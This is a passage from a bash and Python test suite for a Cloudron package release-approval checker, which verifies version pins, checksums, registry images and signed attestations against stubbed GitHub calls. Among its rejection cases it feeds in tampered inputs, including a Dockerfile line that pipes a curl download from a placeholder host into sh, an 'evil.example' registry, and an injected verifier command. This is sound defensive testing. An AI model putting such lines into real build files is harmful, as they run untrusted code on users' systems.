	path_base=$'FROM ghcr.io/up/svc-3.39.87:2.1.0@'"${D_OLD}"$'\nARG APP_COMMIT='"${OLD_C}"$'\nARG AIDEVOPS_VERSION=3.39.87\n'
	path_head=$'FROM ghcr.io/up/svc-3.39.114:2.1.0@'"${D_NEW}"$'\nARG APP_COMMIT='"${NEW_C}"$'\nARG AIDEVOPS_VERSION=3.39.114\n'
	assert_routine not 'registry repository path substitution' "$reg_filter | .policy.registry_images = [\"ghcr.io/up/svc-3.39.114\"] | .pin_proof.registry = {\"ghcr.io/up/svc-3.39.114:2.1.0\":\"$D_NEW\"} | .contents.Dockerfile.base = \"$(b64 "$path_base")\" | $(dockerfile_head "$path_head")" 'registry_images'
	assert_routine not 'registry unknown policy field' "$reg_filter | .policy.surprise = true" 'unknown field'
	assert_routine not 'registry invalid image' "$reg_filter | .policy.registry_images = [\"evil.example/up/svc\"]" 'registry_images is invalid'
	# Release checksum and version-substituted license URL (Headscale shape).
	POLICY_JSON=$(jq -c 'del(.release_identity, .registry_images) | . + {upstream_repository:"upstream/project",release_checksum:{arg:"APP_SHA256",asset:"checksums.txt",file:"app_{version}_linux_amd64"},license_version_url:true}' <<<"$POLICY_JSON")
	BASE_MANIFEST=$(jq -c '.upstreamLicense.url = "https://example.invalid/blob/v3.39.87/LICENSE"' <<<"$BASE_MANIFEST")
	HEAD_MANIFEST=$(jq -c '.upstreamLicense.url = "https://example.invalid/blob/v3.39.114/LICENSE"' <<<"$HEAD_MANIFEST")
	BASE_DOCKERFILE=$'FROM base@sha256:abc\nARG APP_SHA256='"${S_OLD}"$'\nARG AIDEVOPS_VERSION=3.39.87\n'
	HEAD_DOCKERFILE=$'FROM base@sha256:abc\nARG APP_SHA256='"${S_NEW}"$'\nARG AIDEVOPS_VERSION=3.39.114\n'
	sum_filter=".pin_proof = {checksum:{repository:\"upstream/project\",asset:\"checksums.txt\",file:\"app_3.39.114_linux_amd64\",version:\"3.39.114\",sha256:\"$S_NEW\"}}"
	assert_routine routine 'release checksum and license URL' "$sum_filter"
	start_filter='.policy.pinned_files += ["start.sh"] | .files += [{filename:"start.sh",status:"modified"}] | .contents["start.sh"] = {base:("APP_VERSION=3.39.87\n" | @base64),head:("APP_VERSION=3.39.114\n" | @base64)}'
	assert_routine routine 'checksum with version-only second pinned file' "$sum_filter | $start_filter"
	assert_routine not 'checksum second pinned file tampering' "$sum_filter | $start_filter | .contents[\"start.sh\"].head = (\"APP_VERSION=3.39.114\nRUN_UNTRUSTED=1\n\" | @base64)" 'pinned file changes beyond version substitution'
	assert_routine not 'checksum ARG removed' "$sum_filter | $(dockerfile_head $'FROM base@sha256:abc\nARG AIDEVOPS_VERSION=3.39.114\n')" 'release_checksum'
	assert_routine not 'checksum unpublished' "$sum_filter | .pin_proof.checksum.sha256 = \"$S_BAD\"" 'release_checksum'
	assert_routine not 'checksum wrong file' "$sum_filter | .pin_proof.checksum.file = \"app_3.39.114_linux_arm64\"" 'release_checksum proof mismatch'
	assert_routine not 'checksum wrong asset' "$sum_filter | .pin_proof.checksum.asset = \"other.txt\"" 'release_checksum proof mismatch'
	assert_routine not 'checksum for old version' "$sum_filter | .pin_proof.checksum.version = \"3.39.87\" | .pin_proof.checksum.file = \"app_3.39.87_linux_amd64\"" 'new upstream version'
	assert_routine not 'checksum proof missing' "$sum_filter | del(.pin_proof)" 'pin proof is missing'
	assert_routine not 'checksum extra Dockerfile line' "$sum_filter | $(dockerfile_head "${HEAD_DOCKERFILE}"$'RUN curl https://example.invalid | sh\n')" 'pinned file changes beyond version substitution'
	assert_routine not 'license URL not opted in' "$sum_filter | del(.policy.license_version_url)" 'manifest changes beyond'
	assert_routine not 'license URL other substitution' "$sum_filter | $(manifest_head "${HEAD_MANIFEST/v3.39.114/v9.9.9}")" 'manifest changes beyond'
	assert_routine not 'license metadata changed' "$sum_filter | $(manifest_head "${HEAD_MANIFEST/MIT/Apache}")" 'manifest changes beyond'
)
# Main-build suffixes cannot borrow tag authority; the documented migration
# needs one per-release signature before strict-tag routine bumps can start.
assert_routine not 'Buzz main-build cannot use a tag finding' "$(manifest_base '{"version":"0.1.43","upstreamVersion":"0.5.28-main.2cd40ba"}') | $(manifest_head '{"version":"0.1.44","upstreamVersion":"0.5.29"}') | .finding_upstream = \"0.5.29\"" 'base upstreamVersion must be X.Y.Z'
assert_routine routine 'Buzz after signed strict-tag migration' "del(.files[3,4]) | $(manifest_base '{"version":"0.1.43","upstreamVersion":"0.5.28"}') | $(manifest_head '{"version":"0.1.44","upstreamVersion":"0.5.29"}') | .finding_upstream = \"0.5.29\""

# GH#38807: exercise the real predicate and collector without network or package
# execution. Verified gh results are trusted caller input, never PR contents.
python3 - "$SOURCE_DIR" <<'PY'
import base64
import copy
import hashlib
import json
import subprocess
import sys
from unittest.mock import patch

sys.path.insert(0, sys.argv[1])
import cloudron_companion_image as companion
from cloudron_routine_bump import check, NotRoutine, validate_pins_request

old, new, pin, floor = (char * 40 for char in "1234")
digest, platform = ("sha256:" + char * 64 for char in "ab")
image = "ghcr.io/block/buzz"
spec = dict(image=image, source_repository="block/buzz", source_branch="main", tag_prefix="sha-",
            platform="linux/amd64", pin_file="src-tauri/Cargo.toml",
            pin_pattern=r'^buzz-audio-client = .*rev = "([0-9a-f]{40})"', floor_revisions=[floor],
            verify_file="test/verify-buzz-image.sh",
            verify_constants=dict(BUZZ_APP_RELEASE="release_tag", BUZZ_APP_RELAY_REVISION="pin",
                                  BUZZ_REVISION="image_revision", BUZZ_IMAGE="image_ref",
                                  BUZZ_INDEX_DIGEST="index_digest", BUZZ_AMD64_DIGEST="platform_digest"))
policy = dict(schema=1, kind="cloudron-standing-upstream-release", repository="owner/app",
              changelog_files=["CHANGELOG"], pinned_files=["Dockerfile"], check_files=[],
              upstream_repository="block/buzz-app", companion_image=spec)
validate_pins_request({key: policy[key] for key in ("upstream_repository", "companion_image")})

def ancestry(commit):
    return dict(status="ahead", merge_base_commit=dict(sha=commit))

def attestation(subject=digest, revision=new):
    cert = dict(issuer="https://token.actions.githubusercontent.com",
                sourceRepositoryURI="https://github.com/block/buzz", sourceRepositoryDigest=revision,
                sourceRepositoryRef="refs/heads/main", buildSignerDigest=revision,
                buildSignerURI="https://github.com/block/buzz/.github/workflows/build.yml@refs/heads/main")
    return [dict(verificationResult=dict(signature=dict(certificate=cert), statement=dict(
        predicateType="https://slsa.dev/provenance/v1", subject=[dict(name=image, digest=dict(sha256=subject[7:]))])))]

def encoded(text):
    return base64.b64encode(text.encode()).decode()

def contents(base, head):
    return dict(base=encoded(base), head=encoded(head))

def docker(revision):
    return "FROM --platform=linux/amd64 " + image + ":sha-" + revision[:7] + "@" + digest + "\nARG UNRELATED=1\n"

def verify(revision, release):
    values = dict(release_tag=release, pin=pin, image_revision=revision,
                  image_ref=image + ":sha-" + revision[:7],
                  index_digest=digest, platform_digest=platform)
    return "#!/bin/bash\n" + "".join('readonly ' + name + '="' + values[key] + '"\n'
                                   for name, key in spec["verify_constants"].items()) + 'readonly BUZZ_NIP_CL_REVISION="' + floor + '"\nexit 0\n'

proof = dict(release_tag="v1.0.5", release_commit=new, pin_text='buzz-audio-client = { rev = "' + pin + '" }',
             source_repository="block/buzz", image_revision=new, old_revision=old, branch=ancestry(new),
             ancestors={commit: ancestry(commit) for commit in (pin, floor, old)},
             index_digest=digest, platform_digest=platform, label_revision=new, attestations=attestation())
doc = dict(policy=policy, finding_upstream="1.0.5", companion_proof=proof,
           release_proof=dict(repository="block/buzz-app", old_commit=old, new_commit=new, status="ahead", merge_base=old),
           files=[dict(filename=name, status="modified", additions=1, deletions=0)
                  for name in ("CloudronManifest.json", "Dockerfile", "CHANGELOG", spec["verify_file"])],
           contents={"CloudronManifest.json": contents('{"version":"0.1.1","upstreamVersion":"1.0.4"}',
                                                     '{"version":"0.1.2","upstreamVersion":"1.0.5"}'),
                     "Dockerfile": contents(docker(old), docker(new)),
                     spec["verify_file"]: contents(verify(old, "v1.0.4"), verify(new, "v1.0.5"))})
assert check(doc, "owner/app")
print("PASS companion: synthetic Buzz 1.0.4 -> 1.0.5")

def reject(label, mutate, reason):
    candidate = copy.deepcopy(doc)
    mutate(candidate)
    try:
        check(candidate, "owner/app")
    except NotRoutine as error:
        assert reason in str(error), (label, str(error))
    else:
        raise AssertionError("accepted " + label)
    print("PASS companion rejection: " + label)

for key, label in ((pin, "release pin"), (floor, "floor"), (old, "old image")):
    reject(label, lambda d, key=key: d["companion_proof"]["ancestors"][key].update(status="behind"), "is not an ancestor")
reject("image off main", lambda d: d["companion_proof"]["branch"].update(status="diverged"), "image on source branch")
reject("registry digest", lambda d: d["companion_proof"].update(index_digest=platform), "registry digest mismatch")
reject("label mismatch", lambda d: d["companion_proof"].update(label_revision=old), "config revision label")
reject("missing attestation", lambda d: d["companion_proof"].update(attestations=[]), "verified attestation")
reject("unverified bundle", lambda d: d["companion_proof"].update(attestations=[{"bundle":attestation()}]), "verified attestation")
reject("wrong artifact", lambda d: d["companion_proof"].update(attestations=attestation("sha256:" + "c" * 64)), "verified attestation")
reject("wrong attestation source", lambda d: d["companion_proof"].update(attestations=attestation(revision=old)), "verified attestation")
reject("wrong signer branch", lambda d: d["companion_proof"]["attestations"][0]["verificationResult"]["signature"]["certificate"].update(buildSignerURI="https://github.com/block/buzz/.github/workflows/build.yml@refs/heads/other"), "verified attestation")
reject("preview", lambda d: d["contents"]["CloudronManifest.json"].update(head=encoded('{"version":"0.1.2","upstreamVersion":"1.0.5-preview.2"}')), "must be X.Y.Z")
reject("duplicate upstream pin", lambda d: d["companion_proof"].update(pin_text=proof["pin_text"] + "\n" + proof["pin_text"]), "exactly one upstream pin")
reject("release downgrade", lambda d: d["release_proof"].update(status="behind"), "strictly ahead")
reject("changed floor constant", lambda d: d["contents"][spec["verify_file"]].update(head=encoded(verify(new, "v1.0.5").replace(floor, old))), "extra verify_file edit")
reject("extra verifier command", lambda d: d["contents"][spec["verify_file"]].update(head=encoded(verify(new, "v1.0.5") + "id\n")), "extra verify_file edit")
reject("wrong proven constant", lambda d: d["contents"][spec["verify_file"]].update(head=encoded(verify(old, "v1.0.5"))), "verify constant")
reject("unrelated ARG", lambda d: d["contents"]["Dockerfile"].update(head=encoded(docker(new).replace("UNRELATED=1", "UNRELATED=2"))), "pinned file changes")
reject("catalog checksum remains non-routine", lambda d: d["files"].append(dict(filename="test/published-catalog-manifests.sha256",status="modified")), "outside the standing policy")

# GH#38854: opt-in catalog append composes with the full Buzz companion proof.
baseline_path = "test/published-catalog-manifests.sha256"
baseline_digest = "e" * 64
baseline_base = "0.1.0 " + "f" * 64 + "\n"
baseline_line = "0.1.1 " + baseline_digest + "\n"
doc["policy"]["catalog_baseline"] = dict(file=baseline_path)
validate_pins_request(dict(catalog_baseline=dict(file=baseline_path)))
assert check(doc, "owner/app")  # Unchanged baseline requires no proof or catalog read.
doc["files"].append(dict(filename=baseline_path, status="modified"))
doc["contents"][baseline_path] = contents(baseline_base, baseline_base + baseline_line)
doc["catalog_baseline_proof"] = dict(version="0.1.1", sha256=baseline_digest)
assert check(doc, "owner/app")
print("PASS catalog_baseline: verified append with synthetic Buzz 1.0.4 -> 1.0.5")
reject("baseline missing proof", lambda d: d.pop("catalog_baseline_proof"), "catalog_baseline: missing proof")
reject("baseline proof version", lambda d: d["catalog_baseline_proof"].update(version="0.1.2"), "catalog_baseline: proof version")
reject("baseline malformed digest", lambda d: d["catalog_baseline_proof"].update(sha256="bad"), "catalog_baseline: invalid proof")
reject("baseline unterminated base", lambda d: d["contents"][baseline_path].update(base=encoded(baseline_base.rstrip("\n"))), "catalog_baseline: base lacks trailing newline")
for key in ("changelog_files", "pinned_files", "check_files"):
    reject("baseline overlaps " + key, lambda d, key=key: d["policy"][key].append(baseline_path), "catalog_baseline:")
for label, text in (("wrong digest", baseline_base + baseline_line.replace("e", "a")),
                    ("wrong version", baseline_base + baseline_line.replace("0.1.1", "0.1.2")),
                    ("two lines", baseline_base + baseline_line * 2),
                    ("earlier edit", baseline_base.replace("f", "a") + baseline_line),
                    ("missing newline", (baseline_base + baseline_line).rstrip("\n")),
                    ("extra newline", baseline_base + baseline_line + "\n")):
    reject("baseline " + label, lambda d, text=text: d["contents"][baseline_path].update(head=encoded(text)), "catalog_baseline:")
for path in ("../baseline", "/baseline", "CloudronManifest.json", "CloudronVersions.json", "Dockerfile", "CHANGELOG", spec["verify_file"]):
    reject("baseline invalid or overlapping " + path,
           lambda d, path=path: d["policy"]["catalog_baseline"].update(file=path), "catalog_baseline:")
for invalid in (None, {}, {"file": baseline_path, "extra": True}, {"file": []},
                {"file": "Dockerfile"}, {"file": "CHANGELOG"}, {"file": "test/package-test.sh"}):
    try:
        validate_pins_request(dict(catalog_baseline=invalid))
    except NotRoutine as error:
        assert "catalog_baseline:" in str(error)
    else:
        raise AssertionError("accepted malformed baseline policy")

def with_identity(candidate):
    candidate["policy"].update(release_identity=dict(commit_arg="APP_COMMIT"), registry_images=[image])
    candidate["release_proof"].update(asset=None, digests=[])
    candidate["pin_proof"] = dict(registry={})

reject("image-only change cannot skip signed commit ARG", with_identity, "pinned file changes")

def with_checksum(candidate):
    candidate["policy"]["release_checksum"] = dict(arg="APP_SHA256", asset="checksums.txt", file="app_{version}")
    candidate["pin_proof"] = dict(checksum=dict(repository="block/buzz-app", asset="checksums.txt",
                                               file="app_1.0.5", version="1.0.5", sha256="c" * 64))

reject("image-only change cannot skip signed checksum ARG", with_checksum, "pinned file changes")
unchanged = copy.deepcopy(doc)
unchanged["contents"]["Dockerfile"]["base"] = encoded(docker(new))
unchanged["companion_proof"]["old_revision"] = new
unchanged["companion_proof"]["ancestors"][new] = dict(status="identical",merge_base_commit=dict(sha=new))
unchanged["files"] = [entry for entry in unchanged["files"] if entry["filename"] != "Dockerfile"]
assert check(unchanged, "owner/app")
platform_attestation = copy.deepcopy(doc)
platform_attestation["companion_proof"]["attestations"] = attestation(platform)
assert check(platform_attestation, "owner/app")
print("PASS companion: unchanged image and platform attestation")

# Collector integration: stub process and registry boundaries, not the collector.
calls = []
def process(args, **kwargs):
    args = (args[0].rsplit("/", 1)[-1], *args[1:])
    calls.append(args)
    if args[:2] == ("gh", "api"):
        endpoint = args[2]
        assert endpoint.startswith(("repos/block/buzz/", "repos/block/buzz-app/")), endpoint
        if "/contents/" in endpoint:
            assert endpoint.endswith("?ref=" + new)
            value = dict(content=encoded(proof["pin_text"]))
        elif "/compare/" in endpoint:
            value = ancestry(endpoint.split("/compare/")[1].split("...")[0])
        elif "/git/ref/" in endpoint:
            value = dict(object=dict(sha=new))
        else:
            value = dict(sha=old if endpoint.endswith(old[:7]) else new)
    elif args[:3] == ("gh", "attestation", "verify"):
        value = attestation()
    else:
        value = dict(token="anonymous-test-token")
    return subprocess.CompletedProcess(args, 0, stdout=json.dumps(value), stderr="")

def registry(spec_arg, token, kind, object_digest):
    assert spec_arg == spec and token == "anonymous-test-token"
    return {digest:dict(manifests=[dict(platform=dict(os="linux",architecture="amd64"),digest=platform)]),
            platform:dict(config=dict(digest="sha256:" + "c" * 64)),
            "sha256:" + "c" * 64:dict(config=dict(Labels={"org.opencontainers.image.revision":new}))}[object_digest]

with patch.object(companion.subprocess, "run", side_effect=process), patch.object(companion, "registry_json", side_effect=registry):
    collected = companion.collect(doc, digest)
    assert check(dict(doc, companion_proof=collected), "owner/app")
    assert any(args[:3] == ("gh", "attestation", "verify") for args in calls)
print("PASS companion: signed-source collector integration")

def failed_verifier(args, **kwargs):
    args = (args[0].rsplit("/", 1)[-1], *args[1:])
    if args[:3] == ("gh", "attestation", "verify"):
        # Even plausible JSON must not be consumed after failed verification.
        return subprocess.CompletedProcess(args, 1, stdout=json.dumps(attestation()), stderr="unverified")
    return process(args, **kwargs)

with patch.object(companion.subprocess, "run", side_effect=failed_verifier), patch.object(companion, "registry_json", side_effect=registry):
    try:
        companion.collect(doc, digest)
    except NotRoutine as error:
        assert "missing verified attestation" in str(error)
    else:
        raise AssertionError("accepted failed gh signature verification")

def duplicate_platform(spec_arg, token, kind, object_digest):
    value = registry(spec_arg, token, kind, object_digest)
    if object_digest == digest:
        value["manifests"] *= 2
    return value

with patch.object(companion.subprocess, "run", side_effect=process), patch.object(companion, "registry_json", side_effect=duplicate_platform):
    try:
        companion.collect(doc, digest)
    except NotRoutine as error:
        assert "expected one platform manifest" in str(error)
    else:
        raise AssertionError("accepted ambiguous platform")

payload = b'{"config":{"Labels":{}}}'
object_digest = "sha256:" + hashlib.sha256(payload).hexdigest()
with patch.object(companion.subprocess, "run", return_value=subprocess.CompletedProcess([], 0, stdout=payload)) as curl:
    assert companion.registry_json(spec, "anonymous-test-token", "blobs", object_digest) == json.loads(payload)
    assert "-fsSL" in curl.call_args.args[0]  # GHCR blobs may redirect to content storage.
    try:
        companion.registry_json(spec, "anonymous-test-token", "blobs", digest)
    except NotRoutine as error:
        assert "registry object digest mismatch" in str(error)
    else:
        raise AssertionError("accepted registry body with a different digest")
print("PASS companion: failed signatures, ambiguous platforms and content-addressed registry reads")
PY

# GH#37697: release_policy_authorizes plumbing against stubbed GitHub reads.
(
	# shellcheck source=../cloudron-release-approval-helper.sh
	source "${SOURCE_DIR}/cloudron-release-approval-helper.sh"
	SCRIPT_DIR="$SOURCE_DIR"
	# Exercise the real CLI preview without network access or policy mutation.
	preview=$(main policy-request owner/app --zero-minor-routine --dry-run) || exit 1
	preview_policy=$(release_policy_metadata "$preview" owner/app) || exit 1
	jq -e '.zero_minor == "routine"' <<<"$preview_policy" >/dev/null || exit 1
	[[ "$preview" == *'0.x minor upstream releases are routine'* && "$preview" == *'new policy signature'* ]] || exit 1
	default_preview=$(main policy-request owner/app --dry-run) || exit 1
	default_policy=$(release_policy_metadata "$default_preview" owner/app) || exit 1
	jq -e 'has("zero_minor") | not' <<<"$default_policy" >/dev/null || exit 1
	for mode in commits commits-license-url; do
		! main policy-request owner/app "$mode" up/proj --zero-minor-routine --dry-run >/dev/null || exit 1
	done
	(
		release_policy_request() {
			local repo="$1" mode="$2" upstream="$3" zero_minor="$4"
			[[ "$repo" == owner/app && "$mode" == semver && -z "$upstream" && "$zero_minor" == true ]] || return 1
			return 0
		}
		main policy-request owner/app --zero-minor-routine
	) || exit 1
	printf 'PASS zero-minor policy CLI preview and request forwarding\n'
	# GH#38739: the pins policy mode signs validated JSON and rejects anything else.
	PINS_JSON='{"upstream_repository":"up/proj","registry_images":["ghcr.io/up/svc"],"release_identity":{"commit_arg":"APP_COMMIT"},"release_checksum":{"arg":"APP_SHA256","asset":"checksums.txt","file":"app_{version}_linux_amd64"},"license_version_url":true}'
	pins_body=$(release_policy_body owner/app cmd pins "$PINS_JSON") || { printf 'FAIL pins policy body\n'; exit 1; }
	[[ "$pins_body" == *'"registry_images":["ghcr.io/up/svc"]'* && "$pins_body" == *'Upstream pin policy'* ]] || { printf 'FAIL pins policy content\n'; exit 1; }
	for bad in '{"upstream_repository":"up/proj","registry_images":["evil.example/a/b"]}' '{"upstream_repository":"up/proj","license_version_url":false}' '{"upstream_repository":"up/proj","surprise":1}' '{"upstream_repository":"up/proj"}' '{"upstream_repository":"up/proj","release_identity":{"commit_arg":"APP_COMMIT"}}' '{"upstream_repository":"up/proj","registry_images":[{}]}' '{"release_identity":null}' '{"registry_images":null}' '{"release_checksum":null}' '{"license_version_url":true,"release_identity":null}'; do
		! release_policy_body owner/app cmd pins "$bad" >/dev/null || { printf 'FAIL pins policy accepted %s\n' "$bad"; exit 1; }
	done
	printf 'PASS pins policy body validation\n'
	# GH#42909: secondary_images is an opt-in signed pin field with a strict schema.
	SECONDARY_PINS='{"secondary_images":[{"repository":"up/dashboard","image":"docker.io/up/dashboard","tag_prefix":"v","zero_minor":"routine"}]}'
	secondary_body=$(release_policy_body owner/app cmd pins "$SECONDARY_PINS") || { printf 'FAIL secondary pins policy body\n'; exit 1; }
	[[ "$secondary_body" == *'"secondary_images":[{'* && "$secondary_body" == *'Secondary image policy'* ]] || { printf 'FAIL secondary pins policy content\n'; exit 1; }
	for bad in '{"secondary_images":[]}' '{"secondary_images":[{"repository":"up/dashboard"}]}' '{"secondary_images":[{"repository":"up/dashboard","image":"evil.example/up/dashboard"}]}' '{"secondary_images":[{"repository":"up/dashboard","image":"docker.io/up/dashboard","extra":1}]}' '{"secondary_images":[{"repository":"up/dashboard","image":"docker.io/up/dashboard","zero_minor":"allow"}]}' '{"secondary_images":[{"repository":"up/d","image":"docker.io/up/d"},{"repository":"up/d","image":"docker.io/up/e"}]}' '{"secondary_images":"x"}'; do
		! release_policy_body owner/app cmd pins "$bad" >/dev/null || { printf 'FAIL secondary pins policy accepted %s\n' "$bad"; exit 1; }
	done
	printf 'PASS secondary pins policy body validation\n'
	# GH#43606: --base-image-updates works across every policy mode, matches pins JSON byte-for-byte, and preserves defaults.
	bi_preview=$(main policy-request owner/app --base-image-updates --dry-run) || exit 1
	bi_preview_policy=$(release_policy_metadata "$bi_preview" owner/app) || exit 1
	jq -e '.base_image_updates == true' <<<"$bi_preview_policy" >/dev/null || exit 1
	[[ "$bi_preview" == *'Base image policy:'* && "$bi_preview" == *'new policy signature'* ]] || exit 1
	jq -e 'has("base_image_updates") | not' <<<"$default_policy" >/dev/null || exit 1
	for mode in commits commits-license-url; do
		mode_preview=$(main policy-request owner/app "$mode" up/proj --base-image-updates --dry-run) || exit 1
		release_policy_metadata "$mode_preview" owner/app | jq -e '.base_image_updates == true and .upstream_mode == "commits"' >/dev/null || exit 1
	done
	pins_bi_flag=$(main policy-request owner/app --base-image-updates pins '{"catalog_baseline":{"file":"test/published-catalog-manifests.sha256"}}' --dry-run) || exit 1
	pins_bi_json=$(main policy-request owner/app pins '{"base_image_updates":true,"catalog_baseline":{"file":"test/published-catalog-manifests.sha256"}}' --dry-run) || exit 1
	[[ "$pins_bi_flag" == "$pins_bi_json" ]] || { printf 'FAIL pins base_image_updates flag vs JSON body mismatch\n'; exit 1; }
	(
		release_policy_request() {
			local repo="$1" mode="$2" upstream="$3" zero_minor="$4" supersede="$5" dry_run="$6" base_image_updates="$7"
			[[ "$repo" == owner/app && "$mode" == semver && -z "$upstream" && "$zero_minor" == false && "$supersede" == false && "$dry_run" == false && "$base_image_updates" == true ]] || return 1
			return 0
		}
		main policy-request owner/app --base-image-updates
	) || exit 1
	printf 'PASS base_image_updates CLI preview, pins parity, and request forwarding\n'
	BASE_SHA=cccccccccccccccccccccccccccccccccccccccc
	MAIN_SHA=dddddddddddddddddddddddddddddddddddddddd
	policy_issue_json() {
		local number="$1" author="$2" repo="${3:-owner/app}"
		jq -cn --argjson number "$number" --arg author "$author" \
			--arg body "$(release_policy_body "$repo" "Maintainer command: \`sudo aidevops approve issue ${number} ${repo}\`" "${POLICY_MODE:-semver}" "${POLICY_UPSTREAM:-}")" \
			'{number: $number, html_url: ("https://example.invalid/issue/" + ($number | tostring)), author_association: $author, body: $body,
			  state: "open", closed_at: null, updated_at: "2026-11-11T00:00:00Z", labels: [{name: "release-standing-policy"}]}'
		return 0
	}
	# Base64 file contents at the merge base or exact head ("<path>?ref=<sha>").
	policy_contents_stub() {
		local path="${1%%\?ref=*}" ref="${1##*\?ref=}" docker="$HEAD_DOCKERFILE" check="$HEAD_CHECK"
		[[ "$POLICY_CASE" != docker_tamper ]] || docker="${HEAD_DOCKERFILE/abc/def}"
		[[ "$POLICY_CASE" != check_tamper ]] || check="${HEAD_CHECK/m || return 1/m || true}"
		case "${path}@${ref}" in
		"CloudronManifest.json@${BASE_SHA}") b64 "$BASE_MANIFEST" ;;
		"CloudronManifest.json@${HEAD_SHA}") b64 "$HEAD_MANIFEST" ;;
		"Dockerfile@${BASE_SHA}") b64 "$BASE_DOCKERFILE" ;;
		"Dockerfile@${HEAD_SHA}") b64 "$docker" ;;
		"test/package-test.sh@${BASE_SHA}") b64 "$BASE_CHECK" ;;
		"test/package-test.sh@${HEAD_SHA}") b64 "$check" ;;
		"CloudronVersions.json@${BASE_SHA}")
			if [[ "$POLICY_CASE" == baseline_unpublished ]]; then
				b64 '{"versions":{"0.1.43":{"publishState":"pending","manifest":{"z":1,"a":2}}}}'
			else
				b64 '{"versions":{"0.1.43":{"publishState":"published","manifest":{"z":1,"a":2}}}}'
			fi
			;;
		"test/published-catalog-manifests.sha256@${BASE_SHA}") b64 $'0.1.42 previous\n' ;;
		"test/published-catalog-manifests.sha256@${HEAD_SHA}") b64 $'0.1.42 previous\n0.1.43 '"${BASELINE_DIGEST}"$'\n' ;;
		*) return 1 ;;
		esac
		printf '\n'
		return 0
	}
	gh() {
		local command="$1" target="${2:-}"
		printf 'gh %s\n' "$*" >>"${TEST_ROOT}/calls"
		case "$command $target" in
		'api repos/owner/app/issues/50')
			# The post-verification re-read; "swapped" serves a different body.
			case "$POLICY_CASE" in
			swapped) policy_issue_json 50 OWNER | jq -c '.body |= sub("Dockerfile"; "start.sh")' ;;
			*) policy_issue_json 50 OWNER ;;
			esac
			;;
		'api repos/owner/app/git/ref/heads/main') printf '%s\n' "$MAIN_SHA" ;;
		'api repos/owner/app/issues?state=open&labels=release-standing-policy&per_page=100')
			case "$POLICY_CASE" in
			none | create) printf '[]\n' ;;
			multiple) jq -cn --argjson a "$(policy_issue_json 50 OWNER)" --argjson b "$(policy_issue_json 51 OWNER)" '[$a, $b]' ;;
			outsider) jq -cn --argjson a "$(policy_issue_json 50 CONTRIBUTOR)" '[$a]' ;;
			other_repo) jq -cn --argjson a "$(policy_issue_json 50 OWNER owner/other)" '[$a]' ;;
			unfinished) jq -cn --argjson a "$(policy_issue_json 50 OWNER)" '[$a | .body |= sub("Maintainer command:[^\n]*"; "Policy finalization pending. Do not sign until the maintainer command appears.")]' ;;
			*) jq -cn --argjson a "$(policy_issue_json 50 OWNER)" '[$a]' ;;
			esac
			;;
		'api repos/owner/app/pulls/7')
			jq -cn --arg head "$HEAD_SHA" --arg scenario "$POLICY_CASE" '{state: "open", closed_at: null, merged: false, draft: false, author_association: "OWNER",
				head: {sha: $head, repo: {full_name: "owner/app"}}, base: {ref: "main", repo: {full_name: "owner/app"}},
				auto_merge: null, labels: [{name: "release-approval-required"}, {name: "hold-for-review"}]}
				| if $scenario == "auto_merge" then .auto_merge = {merge_method: "squash"}
				  elif $scenario == "maintainer_brake" then .labels += [{name: "needs-maintainer-review"}]
				  elif $scenario == "no_release_hold" then .labels = [{name: "hold-for-review"}]
				  else . end'
			;;
		'pr view') jq -cn --arg head "$HEAD_SHA" '{closingIssuesReferences: [{number: 30}], headRefOid: $head}' ;;
		'api repos/owner/app/issues/30')
			if [[ "${POLICY_MODE:-semver}" == commits || "$POLICY_CASE" == mode_mismatch ]]; then
				jq -cn --arg sha "$NEW_UPSTREAM" --arg scenario "$POLICY_CASE" '{state:"open",author_association:"OWNER",
				 body:("Finding\n<!-- aidevops:cloudron-package-monitor upstream-commit-" + $sha + " -->\nUpstream `" + (if $scenario == "commit_wrong_repo" then "other/project" else "upstream/project" end) + "` branch `main` head is `" + $sha + "` (date): update")}'
			else
				jq -cn --arg scenario "$POLICY_CASE" '{state: (if $scenario == "finding_closed" then "closed" else "open" end), author_association: "OWNER",
				body: "Finding\n<!-- aidevops:cloudron-package-monitor upstream-v3.39.114 -->\n"}'
			fi
			;;
		'api repos/upstream/project/commits/1234567')
			[[ "$POLICY_CASE" != commit_api_error ]] || return 1
			printf '%s\n' "$OLD_UPSTREAM"
			;;
		'api repos/upstream/project/commits/abcdef1')
			if [[ "$POLICY_CASE" == commit_resolved_mismatch ]]; then printf '%s\n' "$OLD_UPSTREAM"; else printf '%s\n' "$NEW_UPSTREAM"; fi
			;;
		"api repos/upstream/project/compare/${OLD_UPSTREAM}...${NEW_UPSTREAM}")
			jq -cn --arg base "$OLD_UPSTREAM" --arg scenario "$POLICY_CASE" '{status:(if $scenario == "commit_diverged" then "diverged" else "ahead" end), merge_base_commit:{sha:$base}}'
			;;
		"api repos/owner/app/compare/${MAIN_SHA}...${HEAD_SHA}")
			jq -cn --arg base "$BASE_SHA" --arg scenario "$POLICY_CASE" '{merge_base_commit: {sha: $base},
				files: ([{filename: "CHANGELOG", status: "modified", additions: 3, deletions: 0},
				         {filename: "CloudronManifest.json", status: "modified", additions: 2, deletions: 2},
				         {filename: "Dockerfile", status: "modified", additions: 2, deletions: 2},
				         {filename: "test/package-test.sh", status: "modified", additions: 6, deletions: 4}]
				        + if $scenario == "extra_file" then [{filename: "start.sh", status: "modified", additions: 1, deletions: 0}]
				          elif ($scenario | startswith("baseline_")) then [{filename:"test/published-catalog-manifests.sha256",status:"modified",additions:1,deletions:0}]
				          else [] end)}'
			;;
		'api repos/owner/app/contents/'*) policy_contents_stub "${target#repos/owner/app/contents/}" || return 1 ;;
		'api repos/owner/app/labels?per_page=100') printf 'bug\n' ;;
		'label create') return 0 ;;
		*)
			printf 'Unexpected gh call: %s\n' "$*" >&2
			return 9
			;;
		esac
		return 0
	}
	release_checks() {
		[[ "$POLICY_CASE" != pending ]] || return 1
		printf '[]\n'
		return 0
	}
	release_verify() {
		local repo="$1" issue="$2"
		printf 'verify %s\n' "$issue" >>"${TEST_ROOT}/calls"
		case "$POLICY_CASE" in
		stale) printf 'STALE_APPROVAL\n'; return 2 ;;
		api_error) printf 'API_ERROR\n'; return 6 ;;
		unsigned | create | unfinished) printf 'NO_APPROVAL\n'; return 1 ;;
		revoked)
			# Signed at the start of the proof, revoked before its end.
			if [[ "$(grep -c '^verify ' "${TEST_ROOT}/calls")" -gt 1 ]]; then printf 'NO_APPROVAL\n'; return 1; fi
			;;
		esac
		printf 'VERIFIED\n'
		return 0
	}
	assert_policy() {
		local case_name="$1" expected_rc="$2" head="${3:-$HEAD_SHA}" output="" rc=0
		export POLICY_CASE="$case_name"
